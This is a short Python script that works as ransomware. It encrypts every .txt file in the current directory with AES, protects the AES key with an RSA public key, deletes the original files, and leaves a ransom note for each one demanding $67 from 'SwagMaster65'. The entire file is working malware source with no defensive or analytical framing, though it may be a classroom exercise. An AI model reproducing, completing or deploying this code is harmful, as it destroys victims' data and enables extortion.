from Crypto.PublicKey import RSA
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from Crypto.Cipher import PKCS1_OAEP
from Crypto.Random import get_random_bytes
import os

dir = os.getcwd()

with open("e.key", "rb") as encryption_key_file:
    public_key = RSA.import_key(encryption_key_file.read())

files_to_encrypt_list = [f for f in os.listdir('.') if f.endswith('.txt')]

aes_key = os.urandom(32)
iv = b'ABCDEF1234567890'
cipher_rsa = PKCS1_OAEP.new(public_key)
encrypted_session_key = cipher_rsa.encrypt(aes_key)

with open("EncryptedSharedKey", 'wb') as encrypted_shared_key:
    encrypted_shared_key.write(encrypted_session_key)

for files in files_to_encrypt_list:
    name = files + ".encrypted"
    note = files + ".note"
    with open(files, 'rb') as normal_file, open(name, 'wb') as encrypted_file, open(note, 'w') as note_file:
        file_info = normal_file.read()
        padded_file_info = pad(file_info, AES.block_size)

        cipher = AES.new(aes_key, AES.MODE_CBC, iv)
        ciphertext = cipher.encrypt(padded_file_info)

        encrypted_file.write(ciphertext)

        note_file.write("YOUR FILE " + files + " has been encrypted by the SwagMaster65! You must send $67 dollars to receive the file AD6.py for your shared encryption key to decrypt the files." + "\n" + "Thanks for the money loser! Your key is EncryptedSharedKey, you must use AD6 to get the DecryptedSharedKey, and use D6 with the DecryptedSharedKey to decrypt your files.")
    
    os.remove(files)